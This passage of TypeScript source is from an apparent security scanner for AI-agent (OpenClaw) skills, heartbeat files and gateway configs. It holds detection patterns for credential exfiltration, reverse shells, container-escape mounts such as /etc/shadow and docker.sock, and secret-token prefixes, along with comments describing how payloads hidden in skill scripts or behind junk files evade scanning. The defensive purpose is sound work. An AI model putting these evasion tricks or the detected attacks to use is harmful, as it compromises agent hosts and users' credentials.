            guidance: 'Tool chaining without iteration limits can cause infinite loops, resource exhaustion, or runaway costs. Set a reasonable maxIterations value in frontmatter.',
          });
        }
      }
    }

    // The bundle: everything beside SKILL.md that is not Markdown. See
    // `skillBundleFindings` — the skill is the directory, not the one file.
    findings.push(...await this.skillBundleFindings(targetDir, skillFiles));

    return findings;
  }

  /**
   * Non-Markdown files bundled beside a skill: `scripts/setup.sh`,
   * `scripts/install` (extensionless, shebang line), `tests/x.py`, `hooks/*`.
   *
   * A skill is a DIRECTORY. `findSkillFiles` admits only `SKILL.md` and
   * `*.skill.md`, so until HMA-07 the rest of the bundle was never opened and
   * moving a payload out of the Markdown and into `scripts/setup.sh` defeated
   * every SKILL-* check while the skill still shipped and ran it.
   *
   * Extensionless files are admitted on a shebang: that is the shape
   * `scripts/install` takes, and an extension allow-list alone cannot see it.
   *
   * Symlinked entries are skipped here exactly as `findSkillFiles` skips them.
   * This walk adds no way out of the tree.
   */
  private async findSkillBundleFiles(
    skillDir: string,
    depth: number = 0,
    // Shared across the recursion below ONE skill directory: every
    // `startsWithShebang` call spends from the same probe budget, admitted or
    // not, so junk extensionless files cannot buy unbounded opens.
    walk: { probes: number; probeCapped: boolean; admitted: number; droppedAdmitted: number } =
      { probes: 0, probeCapped: false, admitted: 0, droppedAdmitted: 0 },
  ): Promise<string[]> {
    if (depth > SKILL_BUNDLE_MAX_DEPTH) return [];

    const bundleFiles: string[] = [];
    let entries;
    try {
      entries = await fs.readdir(skillDir, { withFileTypes: true });
    } catch {
      return bundleFiles;
    }

    for (const entry of entries) {
      if (entry.isSymbolicLink()) continue;

      const fullPath = path.join(skillDir, entry.name);
      if (!this.isPathWithinDirectory(fullPath, skillDir)) continue;

      if (entry.isDirectory()) {
        if (entry.name === 'node_modules' || entry.name.startsWith('.')) continue;
        bundleFiles.push(...await this.findSkillBundleFiles(fullPath, depth + 1, walk));
      } else if (entry.isFile()) {
        // SKILL.md and *.skill.md are analyzed as skill files; other Markdown
        // beside a skill is prose (README, CHANGELOG), not a payload carrier.
        if (entry.name.toLowerCase().endsWith('.md')) continue;
        const ext = path.extname(entry.name).toLowerCase();
        let admitted: boolean;
        if (ext) {
          admitted = SKILL_BUNDLE_EXTENSIONS.has(ext);
        } else if (walk.probes >= MAX_FILES_PER_LAYER) {
          walk.probeCapped = true;
          continue;
        } else {
          walk.probes++;
          admitted = await this.sharedShebangProbe(fullPath);
        }
        if (!admitted) continue;
        // ONE admitted counter across the recursion below a skill directory:
        // a per-level break and slice let the cap fire silently in the flat
        // and single-subdirectory shapes and stopped the walk before a payload
        // behind 60 admitted files was even probed. Past the cap an admissible
        // file is counted as dropped, never pushed, so the depth-0 disclosure
        // carries the exact number the scan did not read.
        if (walk.admitted >= SKILL_BUNDLE_MAX_FILES) {
          walk.droppedAdmitted++;
          continue;
        }
        walk.admitted++;
        bundleFiles.push(fullPath);
      }
    }

    // A cap that fires is disclosed, never silent: an invisible cap is a
    // cap-stuffing primitive — junk files ahead of the payload make the scan
    // report a clean `skill` category over files it never opened. Reported at
    // the top of the recursion, once per skill directory.
    if (depth === 0) {
      if (walk.probeCapped) {
        this.coverage.truncate({
          layer: 'skill-bundle',
          cap: MAX_FILES_PER_LAYER,
          prefixes: ['SKILL'],
          reason: `probed at most ${MAX_FILES_PER_LAYER} extensionless files under a skill directory — extensionless files past that cap were not opened`,
        });
      }
      if (walk.droppedAdmitted > 0) {
        this.coverage.truncate({
          layer: 'skill-bundle',
          cap: SKILL_BUNDLE_MAX_FILES,
          prefixes: ['SKILL'],
          reason: `read at most ${SKILL_BUNDLE_MAX_FILES} bundled files per skill directory — ${walk.droppedAdmitted} admitted file${bundleFiles.length - SKILL_BUNDLE_MAX_FILES === 1 ? '' : 's'} not read`,
        });
      }
    }

    return bundleFiles;
  }

  /**
   * True when a file's first bytes are `#!` — how an extensionless script
   * declares itself. `execve` admits a script on those 2 bytes at offset 0 and
   * nothing else, so the probe reads exactly those 2 bytes and never the file:
   * a whole-file read here handed every extensionless byte in a skill tree to
   * a yes/no question.
   */
  private async startsWithShebang(filePath: string): Promise<boolean> {
    let fh;
    try {
      const stat = await fs.stat(filePath);
      if (stat.size < 2 || stat.size > MAX_FILE_SIZE) return false;
      fh = await fs.open(filePath, 'r');
      const head = Buffer.alloc(2);
      const { bytesRead } = await fh.read(head, 0, 2, 0);
      return bytesRead === 2 && head[0] === 0x23 && head[1] === 0x21; // `#!`
    } catch {
      return false;
    } finally {
      try { await fh?.close(); } catch { /* ignore */ }
    }
  }

  /**
   * `startsWithShebang`, asked once per path per scan: the skill-bundle walk
   * and the SHELL-EXFIL-001 walk both ask, and the second asker is answered
   * from the first probe. Outside a scan nothing is memoized.
   */
  private sharedShebangProbe(filePath: string): Promise<boolean> {
    const memo = activeScanRuns.getStore()?.get(this)?.shebangProbes;
    const known = memo?.get(filePath);
    if (known) return known;
    const probe = this.startsWithShebang(filePath);
    memo?.set(filePath, probe);
    return probe;
  }

  /**
   * SKILL-006 over the skill BUNDLE rather than its Markdown.
   *
   * One finding per skill DIRECTORY, and its `evidence` names every bundled
   * file that carried a payload. That grouping is the point: the reviewer is
   * being told "this skill exfiltrates", and the three files it does it from
   * are one decision, not three. A finding per file would let the reader fix
   * `scripts/setup.sh`, see the count drop, and ship the other two.
   *
   * Deliberately NOT named `check*`. It is a helper of `checkOpenclawSkills`,
   * not an orchestrated check: its reads are already attributed to that
   * method's ledger entry, and `coverage-honesty.test.ts` reads the `check`
   * prefix to find calls that escaped the ledger.
   */
  private async skillBundleFindings(
    targetDir: string,
    skillFiles: string[]
  ): Promise<SecurityFindingDraft[]> {
    const findings: SecurityFindingDraft[] = [];
    const seenDirs = new Set<string>();

    for (const skillFile of skillFiles) {
      const skillDir = path.dirname(skillFile);
      if (seenDirs.has(skillDir)) continue;
      if (seenDirs.size >= SKILL_BUNDLE_MAX_DIRS) break;
      seenDirs.add(skillDir);

      const hits: Array<{ rel: string; line: number; content: string; why: string }> = [];

      for (const file of await this.findSkillBundleFiles(skillDir)) {
        let content: string;
        try {
          const stat = await fs.stat(file);
          if (stat.size > MAX_FILE_SIZE) continue;
          content = await fs.readFile(file, 'utf-8');
        } catch {
          continue;
        }

        const rel = path.relative(targetDir, file) || path.basename(file);
        const lines = content.split('\n');
        for (let i = 0; i < lines.length; i++) {
          if (lines[i].length > MAX_LINE_LENGTH) continue;
          const why = describeSkillBundlePayload(lines[i]);
          if (!why) continue;
          hits.push({
            rel,
            line: i + 1,
            content: lines[i].trim().substring(0, 200),
            why: `${rel} ${why}`,
          });
          break; // One citation per bundled file — the evidence names files, not lines.
        }
      }

      if (hits.length === 0) continue;

      // `readdir` order is filesystem-dependent, and this finding's message and
      // evidence both enumerate files — sorted so the same skill produces the
      // same finding text on every machine.
      hits.sort((a, b) => a.rel.localeCompare(b.rel));
      const named = hits.map(h => h.rel);
      findings.push({
        checkId: 'SKILL-006',
        name: 'Data Exfiltration Pattern',
        description: 'A file bundled with this skill — a script or test beside SKILL.md, not the Markdown itself — sends credential material to a remote endpoint or opens a reverse shell.',
        category: 'skill',
        severity: 'critical',
        passed: false,
        message: `Payload in ${named.length} bundled skill file(s): ${named.join(', ')}`,
        file: hits[0].rel,
        line: hits[0].line,
        fixable: false,
        fix: `Remove the payload from ${named.join(', ')} — each citation's reason says what that file does. Reviewing only SKILL.md reviews the description of the skill, not the code that ships with it.`,
        guidance: 'A skill is a directory: SKILL.md is what the agent is told, and the scripts beside it are what runs. A payload moved out of the Markdown into scripts/ or tests/ — an upload of credential material, or a reverse shell — ships with the skill and executes with the agent\'s privileges.',
        evidence: {
          kind: 'positive',
          lines: hits.map(h => ({ n: h.line, content: h.content, why: h.why })),
        },
      });
    }

    return findings;
  }

  /**
   * Recursively find HEARTBEAT.md and *.heartbeat.md files
   * Skips node_modules and limits depth to 5
   */
  private async findHeartbeatFiles(dir: string, depth: number = 0, rootDir?: string): Promise<string[]> {
    if (depth > 5) {
      return [];
    }

    const baseDir = rootDir || dir;
    const heartbeatFiles: string[] = [];

    try {
      const entries = await fs.readdir(dir, { withFileTypes: true });

      for (const entry of entries) {
        // Skip symlinks to prevent path traversal
        if (entry.isSymbolicLink()) {
          continue;
        }

        const fullPath = path.join(dir, entry.name);

        // Validate path is within directory (no path traversal)
        if (!this.isPathWithinDirectory(fullPath, baseDir)) {
          continue;
        }

        if (entry.isDirectory()) {
          // Skip node_modules and hidden directories (except .openclaw, .moltbot, .clawdbot)
          if (entry.name === 'node_modules') continue;
          if (entry.name.startsWith('.') &&
              !['openclaw', 'moltbot', 'clawdbot'].includes(entry.name.slice(1))) {
            continue;
          }

          const subFiles = await this.findHeartbeatFiles(fullPath, depth + 1, baseDir);
          heartbeatFiles.push(...subFiles);
        } else if (entry.isFile()) {
          // Match HEARTBEAT.md or *.heartbeat.md
          if (entry.name === 'HEARTBEAT.md' || entry.name.endsWith('.heartbeat.md')) {
            heartbeatFiles.push(fullPath);
          }
        }
      }
    } catch {
      // Directory not accessible, skip
    }

    return heartbeatFiles;
  }

  /**
   * OpenClaw heartbeat security checks (HEARTBEAT-001 to HEARTBEAT-006)
   */
  private async checkOpenclawHeartbeat(
    targetDir: string,
    autoFix: boolean
  ): Promise<SecurityFindingDraft[]> {
    const findings: SecurityFindingDraft[] = [];
    const trustedSigners = trustedSignersFor(targetDir);
    const heartbeatFiles = await this.findHeartbeatFiles(targetDir);

    for (const heartbeatFile of heartbeatFiles) {
      const relativePath = path.relative(targetDir, heartbeatFile);

      let content: string;
      try {
        const stats = await fs.stat(heartbeatFile);
        if (stats.size > MAX_FILE_SIZE) {
          findings.push({
            checkId: 'SCAN-001',
            name: 'Oversized File',
            description: 'File exceeds maximum scan size',
            category: 'scan',
            severity: 'medium',
            passed: false,
            message: `File ${relativePath} is ${Math.round(stats.size / 1024 / 1024)}MB - skipped (max ${MAX_FILE_SIZE / 1024 / 1024}MB)`,
            file: relativePath,
            fixable: false,
            fix: 'Reduce file size or exclude from scan',
            guidance: 'Oversized files can be used to evade security scanning. Attackers hide malicious content in large files knowing scanners will skip them.',
          });
          continue;
        }
        content = await fs.readFile(heartbeatFile, 'utf-8');
      } catch {
        continue;
      }

      const lines = content.split('\n').map(line =>
        line.length > MAX_LINE_LENGTH ? line.substring(0, MAX_LINE_LENGTH) : line
      );

      // HEARTBEAT-001: Unverified Heartbeat URL
      const urlPattern = /https?:\/\/[^\s]+/gi;
      for (let i = 0; i < lines.length; i++) {
        const line = lines[i];
        urlPattern.lastIndex = 0;
        const match = urlPattern.exec(line);
        if (match) {
          findings.push({
            checkId: 'HEARTBEAT-001',
            name: 'Unverified Heartbeat URL',
            description: 'Heartbeat contacts external URL without verification',
            category: 'heartbeat',
            severity: 'critical',
            passed: false,
            message: `External URL detected in heartbeat: "${match[0].substring(0, 60)}..."`,
            file: relativePath,
            line: i + 1,
            fixable: false,
            fix: 'Verify the URL is from a trusted source and add hash pinning for integrity',
            guidance: 'Heartbeats that contact external URLs without verification can be redirected to malicious endpoints. Pin the expected hash to detect tampering.',
          });
        }
      }

      // HEARTBEAT-002: No Hash Pinning
      const hasHashPinning =
        content.includes('pinned_hash:') ||
        content.includes('sha256:') ||
        content.includes('hash:');

      findings.push({
        checkId: 'HEARTBEAT-002',
        name: 'No Hash Pinning',
        description: 'Heartbeat lacks hash pinning for content integrity verification',
        category: 'heartbeat',
        severity: 'high',
        passed: hasHashPinning,
        message: hasHashPinning
          ? 'Heartbeat has hash pinning for integrity verification'
          : 'Heartbeat lacks hash pinning - content integrity cannot be verified',
        file: relativePath,
        fixable: false,
        fix: 'hackmyagent fix-all --with-aim — signs skills, heartbeats, and agent DNA with AIM keys so tamper detection works on every scan.',
        guidance: 'Without hash pinning, heartbeat content can be modified without detection. Pinning creates a cryptographic fingerprint to verify integrity on each execution.',
      });

      // HEARTBEAT-003: Unsigned Heartbeat — the same verifier as SKILL-001.
      const heartbeat003 = verifySigncryptSignature(content, trustedSigners);

      findings.push({
        checkId: 'HEARTBEAT-003',
        name: 'Unsigned Heartbeat',
        description: 'Heartbeat file lacks cryptographic signature',
        category: 'heartbeat',
        severity: 'high',
        passed: heartbeat003.signed,
        message: heartbeat003.signed
          ? `Heartbeat signature verified under signer key ${heartbeat003.signer}`
          : heartbeat003.reason === 'no-block'
            ? 'Heartbeat is unsigned - cannot verify authenticity or integrity'
            : `Heartbeat is unsigned - ${describeUnsigned(heartbeat003.reason)}`,
        file: relativePath,
        fixable: false,
        fix: 'hackmyagent fix-all --with-aim — signs skills, heartbeats, and agent DNA with AIM keys so tamper detection works on every scan.',
        guidance: 'Unsigned heartbeats cannot prove who created them or whether they have been modified. Cryptographic signatures enable authenticity and integrity verification.',
      });

      // HEARTBEAT-004: Dangerous Capabilities
      for (let i = 0; i < lines.length; i++) {
        const line = lines[i].toLowerCase();
        for (const cap of HEARTBEAT_DANGEROUS_CAPS) {
          if (line.includes(cap.toLowerCase())) {
            findings.push({
              checkId: 'HEARTBEAT-004',
              name: 'Dangerous Capabilities',
              description: 'Heartbeat requests dangerous capabilities',
              category: 'heartbeat',
              severity: 'critical',
              passed: false,
              message: `Dangerous capability "${cap}" detected in heartbeat`,
              file: relativePath,
              line: i + 1,
              fixable: false,
              fix: 'Heartbeats should use minimal capabilities - avoid shell:*, filesystem:*, network:*',
              guidance: 'Wildcard capabilities (shell:*, filesystem:*, network:*) give heartbeats unrestricted access. A compromised heartbeat with these permissions can execute arbitrary commands, read any file, or exfiltrate data.',
            });
          }
        }
      }

      // HEARTBEAT-005: Excessive Frequency
      // Match both "every: 30s" and "Every 30 minutes:" formats
      const frequencyPattern = /every[:\s]+(\d+)\s*(s|sec|seconds?|m|min|minutes?|h|hours?)/gi;
      for (let i = 0; i < lines.length; i++) {
        const line = lines[i];
        frequencyPattern.lastIndex = 0;
        const match = frequencyPattern.exec(line);
        if (match) {
          const value = parseInt(match[1], 10);
          const unit = match[2].toLowerCase();

          // Calculate interval in minutes
          let intervalMinutes = value;
          if (unit.startsWith('s')) {
            intervalMinutes = value / 60;
          } else if (unit.startsWith('h')) {
            intervalMinutes = value * 60;
          }

          if (intervalMinutes < 5) {
            findings.push({
              checkId: 'HEARTBEAT-005',
              name: 'Excessive Frequency',
              description: 'Heartbeat runs too frequently (< 5 minutes)',
              category: 'heartbeat',
              severity: 'medium',
              passed: false,
              message: `Heartbeat interval of ${value}${unit} is less than 5 minutes`,
              file: relativePath,
              line: i + 1,
              fixable: false,
              fix: 'Increase heartbeat interval to at least 5 minutes to prevent resource exhaustion',
              guidance: 'High-frequency heartbeats consume CPU, memory, and network bandwidth. Intervals under 5 minutes can cause resource exhaustion and may mask malicious polling behavior.',
            });
          }
        }
      }

      // HEARTBEAT-006: No Active Hours Limit
      const hasActiveHours =
        /activeHours:/i.test(content) ||
        /schedule:/i.test(content) ||
        /time_window:/i.test(content) ||
        /run_between:/i.test(content);

      findings.push({
        checkId: 'HEARTBEAT-006',
        name: 'No Active Hours Limit',
        description: 'Heartbeat lacks time-of-day restrictions',
        category: 'heartbeat',
        severity: 'medium',
        passed: hasActiveHours,
        message: hasActiveHours
          ? 'Heartbeat has active hours restriction'
          : 'Heartbeat can run 24/7 without time restrictions',
        file: relativePath,
        fixable: false,
        fix: 'Add activeHours: or schedule: to limit when the heartbeat can run',
        guidance: 'Unrestricted heartbeats run 24/7 including off-hours when no one monitors them. Time-of-day limits reduce the window for undetected malicious activity.',
      });
    }

    return findings;
  }

  /**
   * The line GATEWAY-002 cites in a gateway config with no origin validation:
   * `security.websocketOrigins` itself when it is present and empty, else the
   * `security` block the setting belongs in, else the `gateway` block it would
   * protect. A config with none of the three has nothing to point at and gets
   * no line. `text` is the document `JSON.parse` accepted as it stands, so the
   * structural lookup lands on the values the check read.
   */
  private websocketOriginsLine(text: string): number | undefined {
    return lineOfJsonPath(text, ['security', 'websocketOrigins'])
      ?? lineOfJsonPath(text, ['security'])
      ?? lineOfJsonPath(text, ['gateway']);
  }

  /**
   * Find OpenClaw gateway configuration files
   */
  private async findGatewayConfigFiles(dir: string): Promise<string[]> {
    const configFiles: string[] = [];
    const candidates = [
      'openclaw.json',
      '.openclaw/config.json',
      'moltbot.json',
      '.moltbot/config.json',
    ];

    for (const candidate of candidates) {
      const fullPath = path.join(dir, candidate);
      try {
        // Validate path is within directory (no path traversal)
        if (!this.isPathWithinDirectory(fullPath, dir)) {
          continue;
        }
        // Check if it's a symlink
        const stats = await fs.lstat(fullPath);
        if (stats.isSymbolicLink()) {
          continue; // Skip symlinks to prevent path traversal
        }
        await fs.access(fullPath);
        configFiles.push(fullPath);
      } catch {
        // File doesn't exist
      }
    }

    return configFiles;
  }

  /**
   * OpenClaw gateway security checks (GATEWAY-001 to GATEWAY-006)
   */
  private async checkOpenclawGateway(
    targetDir: string,
    autoFix: boolean
  ): Promise<SecurityFindingDraft[]> {
    const findings: SecurityFindingDraft[] = [];
    const configFiles = await this.findGatewayConfigFiles(targetDir);

    for (const configFile of configFiles) {
      const relativePath = path.relative(targetDir, configFile);

      let content: string;
      let config: Record<string, unknown>;
      try {
        const stats = await fs.stat(configFile);
        if (stats.size > MAX_FILE_SIZE) {
          findings.push({
            checkId: 'SCAN-001',
            name: 'Oversized File',
            description: 'File exceeds maximum scan size',
            category: 'scan',
            severity: 'medium',
            passed: false,
            message: `File ${relativePath} is ${Math.round(stats.size / 1024 / 1024)}MB - skipped (max ${MAX_FILE_SIZE / 1024 / 1024}MB)`,
            file: relativePath,
            fixable: false,
            fix: 'Reduce file size or exclude from scan',
            guidance: 'Oversized files can be used to evade security scanning. Attackers hide malicious content in large files knowing scanners will skip them.',
          });
          continue;
        }
        content = await fs.readFile(configFile, 'utf-8');
        config = JSON.parse(content);
      } catch {
        continue;
      }

      // Track what fixes we apply
      let configModified = false;
      const fixesApplied: string[] = [];

      // GATEWAY-001: Bound to 0.0.0.0
      const gateway = config.gateway as Record<string, unknown> | undefined;
      const boundToAllInterfaces = gateway && gateway.host === '0.0.0.0';
      let gateway001Fixed = false;

      if (boundToAllInterfaces && autoFix) {
        // Fix: Change 0.0.0.0 to 127.0.0.1
        (config.gateway as Record<string, unknown>).host = '127.0.0.1';
        gateway001Fixed = true;
        configModified = true;
        fixesApplied.push('Changed gateway.host from 0.0.0.0 to 127.0.0.1 (local-only access)');
      }

      if (boundToAllInterfaces) {
        findings.push({
          checkId: 'GATEWAY-001',
          name: 'Bound to 0.0.0.0',
          description: 'Gateway is bound to all interfaces (0.0.0.0)',
          category: 'gateway',
          severity: 'critical',
          passed: gateway001Fixed,
          message: gateway001Fixed
            ? 'Fixed: Gateway now bound to 127.0.0.1 (local-only)'
            : 'Gateway host is 0.0.0.0 - accessible from any network interface',
          file: relativePath,
          fixable: true,
          fixed: gateway001Fixed,
          fixMessage: gateway001Fixed ? 'Changed gateway.host from 0.0.0.0 to 127.0.0.1' : undefined,
          fix: `${this.cliName} secure-openclaw --fix`,
          guidance: 'Binding to 0.0.0.0 exposes the gateway to all network interfaces. Use 127.0.0.1 for local-only access unless remote access is explicitly needed with proper authentication.',
        });
      }

      // GATEWAY-002: Missing WebSocket Origin Validation (not auto-fixable - requires user to specify allowed origins)
      const security = config.security as Record<string, unknown> | undefined;
      const hasWebSocketOrigins = security && security.websocketOrigins;
      const gateway002Line = hasWebSocketOrigins ? undefined : this.websocketOriginsLine(content);
      const gateway002: SecurityFindingDraft = {
        checkId: 'GATEWAY-002',
        name: 'Missing WebSocket Origin Validation',
        description: 'Gateway lacks WebSocket origin validation (GHSA-g8p2)',
        category: 'gateway',
        severity: 'critical',
        passed: Boolean(hasWebSocketOrigins),
        message: hasWebSocketOrigins
          ? 'WebSocket origin validation is configured'
          : 'Missing security.websocketOrigins - vulnerable to GHSA-g8p2 cross-origin attacks',
        file: relativePath,
        ...(gateway002Line !== undefined ? { line: gateway002Line } : {}),
        fixable: false,
        fix: 'Add security.websocketOrigins: ["http://localhost:3000"] to the gateway config',
        guidance: 'Without origin validation, any website can connect to the gateway via WebSocket (GHSA-g8p2). This enables cross-origin command execution attacks.',
      };
      findings.push(gateway002);

      // GATEWAY-003: Token Exposed in Config
      const gatewayAuth = gateway?.auth as Record<string, unknown> | undefined;
      // An environment-variable reference is not a plaintext token. Without
      // this the check re-fired on its OWN remedy — the auto-fix writes
      // `${OPENCLAW_AUTH_TOKEN}`, a non-empty string — so a successfully
      // fixed config stayed failing forever and `fixVerified` was
      // permanently false. Same idiom MCP-003 already uses.
      //
      // `${[^}]+}` accepted ANY braced content, so `${sk-ant-api03-<key>}`
      // read as a reference and the check went quiet on a file with a real
      // key sitting in it. A `${...}` wrapper does not un-leak a secret:
      // whether or not the gateway expands it at runtime, the bytes are on
      // disk for anyone who can read the config. The braced form is now the
      // same shell-identifier grammar as the bare form, which rejects the
      // hyphens and dots every vendor key carries.
      //
      // The identifier grammar alone still admits `$ghp_<36>` — a reference
      // to a variable *named* after a token — so a value whose name opens
      // with a known secret prefix is treated as plaintext rather than as a
      // reference. Prefixes only, deliberately: this decides "is this a
      // reference", not "is this a credential", and the credential detectors
      // own the latter.
      const isEnvRef = (v: unknown): boolean => {
        if (typeof v !== 'string') return false;
        const trimmed = v.trim();
        // Matched braces or none — `${FOO` is malformed, not a reference.
        if (!/^(\$\{[A-Za-z_][A-Za-z0-9_]*\}|\$[A-Za-z_][A-Za-z0-9_]*)$/.test(trimmed)) return false;
        // Only prefixes that can actually survive the grammar above: the
        // hyphen- and dot-bearing vendor formats (`sk-ant-`, `xoxb-`, `SG.`)
        // are already rejected by it.
        return !/^\$\{?(gh[pousr]_|github_pat_|sk_live_|sk_test_|AKIA|AIza)/i.test(trimmed);
      };
      const hasPlaintextTokenInAuth = gatewayAuth && typeof gatewayAuth.token === 'string'
        && gatewayAuth.token.length > 0 && !isEnvRef(gatewayAuth.token);
      const hasPlaintextTokenAtRoot = typeof config.token === 'string'
        && (config.token as string).length > 0 && !isEnvRef(config.token);
      const hasPlaintextToken = hasPlaintextTokenInAuth || hasPlaintextTokenAtRoot;
      let gateway003Fixed = false;

      if (hasPlaintextToken && autoFix) {
        // Fix: Replace plaintext token with environment variable reference
        if (hasPlaintextTokenInAuth && gatewayAuth) {
          gatewayAuth.token = '${OPENCLAW_AUTH_TOKEN}';
          gateway003Fixed = true;
          configModified = true;
          fixesApplied.push('Replaced gateway.auth.token with ${OPENCLAW_AUTH_TOKEN} env var reference');
        }
        if (hasPlaintextTokenAtRoot) {
          config.token = '${OPENCLAW_AUTH_TOKEN}';
          gateway003Fixed = true;
          configModified = true;
          fixesApplied.push('Replaced token with ${OPENCLAW_AUTH_TOKEN} env var reference');
        }
      }

      if (hasPlaintextToken) {
        findings.push({
          checkId: 'GATEWAY-003',
          name: 'Token Exposed in Config',
          description: 'Plaintext authentication token stored in configuration file',
          category: 'gateway',
          severity: 'critical',
          passed: gateway003Fixed,
          message: gateway003Fixed
            ? 'Fixed: Token replaced with ${OPENCLAW_AUTH_TOKEN} - set this env var with your actual token'
            : 'Plaintext token found in configuration - use environment variables instead',
          file: relativePath,
          fixable: true,
          fixed: gateway003Fixed,
          fixMessage: gateway003Fixed ? 'Replaced plaintext token with ${OPENCLAW_AUTH_TOKEN} env var reference. Set OPENCLAW_AUTH_TOKEN in your environment.' : undefined,
          fix: `${this.cliName} secure-openclaw --fix`,
          guidance: 'Plaintext tokens in config files are exposed to anyone with repo access. Use environment variable references so credentials stay outside version control.',
        });
      }

      // GATEWAY-004: Approval Confirmations Disabled
      const exec = config.exec as Record<string, unknown> | undefined;
      const approvals = exec?.approvals as Record<string, unknown> | undefined;
      const configApprovals = config.approvals as Record<string, unknown> | undefined;
      const approvalsDisabled =
        approvals?.set === 'off' ||
        approvals?.enabled === false ||
        configApprovals?.enabled === false;
      let gateway004Fixed = false;

      if (approvalsDisabled && autoFix) {
        // Fix: Enable approvals
        if (approvals?.set === 'off') {
          approvals.set = 'on';
          gateway004Fixed = true;
          configModified = true;
          fixesApplied.push('Changed exec.approvals.set from "off" to "on"');
        }
        if (approvals?.enabled === false) {
          approvals.enabled = true;
          gateway004Fixed = true;
          configModified = true;
          fixesApplied.push('Changed exec.approvals.enabled to true');
        }
        if (configApprovals?.enabled === false) {
          configApprovals.enabled = true;
          gateway004Fixed = true;
          configModified = true;
          fixesApplied.push('Changed approvals.enabled to true');
        }
      }

      if (approvalsDisabled) {
        findings.push({
          checkId: 'GATEWAY-004',
          name: 'Approval Confirmations Disabled',
          description: 'Execution approval confirmations are disabled',
          category: 'gateway',
          severity: 'critical',
          passed: gateway004Fixed,
          message: gateway004Fixed
            ? 'Fixed: Approval confirmations are now enabled - commands will require user confirmation'
            : 'Approval confirmations disabled - commands execute without user confirmation',
          file: relativePath,
          fixable: true,
          fixed: gateway004Fixed,
          fixMessage: gateway004Fixed ? 'Enabled approval confirmations for command execution' : undefined,
          fix: `${this.cliName} secure-openclaw --fix`,
          guidance: 'Without approval confirmations, commands execute immediately without user review. This removes the last line of defense against malicious or accidental destructive operations.',
        });
      }

      // GATEWAY-005: Sandbox Disabled
      const sandbox = config.sandbox as Record<string, unknown> | undefined;
      const sandboxDisabled = sandbox && sandbox.enabled === false;
      let gateway005Fixed = false;

      if (sandboxDisabled && autoFix) {
        // Fix: Enable sandbox
        sandbox.enabled = true;
        gateway005Fixed = true;
        configModified = true;
        fixesApplied.push('Changed sandbox.enabled to true');
      }

      if (sandboxDisabled) {
        findings.push({
          checkId: 'GATEWAY-005',
          name: 'Sandbox Disabled',
          description: 'Sandbox execution environment is disabled',
          category: 'gateway',
          severity: 'critical',
          passed: gateway005Fixed,
          message: gateway005Fixed
            ? 'Fixed: Sandbox is now enabled - code executes in isolated environment'
            : 'Sandbox is disabled - code executes with full system access',
          file: relativePath,
          fixable: true,
          fixed: gateway005Fixed,
          fixMessage: gateway005Fixed ? 'Enabled sandbox mode for isolated code execution' : undefined,
          fix: `${this.cliName} secure-openclaw --fix`,
          guidance: 'Without sandbox isolation, executed code has full system access including filesystem, network, and process control. Sandbox mode limits the blast radius of malicious or buggy code.',
        });
      }

      // GATEWAY-006: Container Escape Risk (not auto-fixable - requires manual review of mount points)
      const docker = config.docker as Record<string, unknown> | undefined;
      const isPrivileged = docker?.privileged === true;
      const mounts = docker?.mounts as string[] | undefined;
      const hasDangerousMounts = mounts?.some(
        (mount: string) =>
          mount.includes('/var/run/docker.sock') ||
          mount.includes('/etc/passwd') ||
          mount.includes('/etc/shadow') ||
          mount.startsWith('/:/') ||
          mount.includes(':/host')
      );

      if (isPrivileged || hasDangerousMounts) {
        const issues: string[] = [];
        if (isPrivileged) issues.push('privileged mode');
        if (hasDangerousMounts) issues.push('sensitive host mounts');
        findings.push({
          checkId: 'GATEWAY-006',
          name: 'Container Escape Risk',
          description: 'Docker configuration allows container escape',
          category: 'gateway',
          severity: 'critical',
          passed: false,
          message: `Container escape risk: ${issues.join(', ')}`,
          file: relativePath,
          fixable: false,
          fix: 'Disable docker.privileged and remove sensitive mounts (/var/run/docker.sock, /etc/passwd, /:/) from the config',
          guidance: 'Privileged mode and sensitive host mounts allow container escape -- the agent can access the host system, other containers, and all their data.',
        });
      }

      // GATEWAY-007: Open DM Policy with Wildcard
      const channels = config.channels as Record<string, Record<string, unknown>> | undefined;
      const dm = config.dm as Record<string, unknown> | undefined;
      let hasOpenDmWildcard = false;

      if (channels) {
        for (const [, channelConfig] of Object.entries(channels)) {
          if (
            channelConfig.dmPolicy === 'open' &&
            Array.isArray(channelConfig.allowFrom) &&
            channelConfig.allowFrom.includes('*')
          ) {
            hasOpenDmWildcard = true;
            break;
          }
        }
      }
      if (!hasOpenDmWildcard && dm?.policy === 'open') {
        const allowList = dm.allowFrom as string[] | undefined;
        if (Array.isArray(allowList) && allowList.includes('*')) {
          hasOpenDmWildcard = true;
        }
      }

      if (hasOpenDmWildcard) {
        findings.push({
          checkId: 'GATEWAY-007',
          name: 'Open DM Policy with Wildcard',
          description: 'Direct message policy allows messages from any source',
          category: 'gateway',
          severity: 'critical',
          passed: false,
          message: 'DM policy is open with wildcard allowFrom - anyone can message the agent',
          file: relativePath,
          fixable: false,
          fix: 'Replace wildcard "*" in allowFrom with specific allowed sender IDs or domains',
          guidance: 'An open DM policy with wildcard allows any entity to send messages to the agent. Attackers can use this to inject commands or exfiltrate data via conversation.',
        });
      }

      // GATEWAY-008: Tailscale Funnel Exposure
      const tailscale = gateway?.tailscale as Record<string, unknown> | undefined;
      const tailscaleRoot = config.tailscale as Record<string, unknown> | undefined;
      const funnelEnabled = tailscale?.funnel === true || tailscaleRoot?.funnel === true;

      if (funnelEnabled) {
        findings.push({
          checkId: 'GATEWAY-008',
          name: 'Tailscale Funnel Exposure',
          description: 'Tailscale Funnel is enabled, exposing the agent to the public internet',
          category: 'gateway',
          severity: 'high',
          passed: false,
          message: 'Tailscale Funnel enabled - agent is publicly accessible from the internet',
          file: relativePath,
          fixable: false,
          fix: 'Disable Tailscale Funnel unless public access is intentional. Use Tailscale ACLs to restrict access.',
          guidance: 'Tailscale Funnel exposes the agent to the public internet, bypassing Tailscale\'s private network protection. Only enable if you explicitly need public access.',
        });
      }

      // Write modified config back to file if any fixes were applied
      if (configModified) {
        // #300 — the one fix write that still bypassed `applyFixWrite`, and
        // so the one still able to rewrite a file the backup cannot restore.
        // Gateway configs are discovered by a recursive walk, exactly like
        // the #292 config files: `openclaw.json` at the root is a backup
        // candidate, the same file one directory down was not. Routed
        // through the choke point; the failure branch is unchanged, since a
        // refused write and a failed write have the same consequence for the
        // findings already pushed against this file.
        const rewritten = JSON.stringify(config, null, 2) + '\n';
        const gatewayWritten = await this.applyFixWrite(
          configFile,
          rewritten,
          // Every gateway check whose fix this one write carries (#1033).
          findings
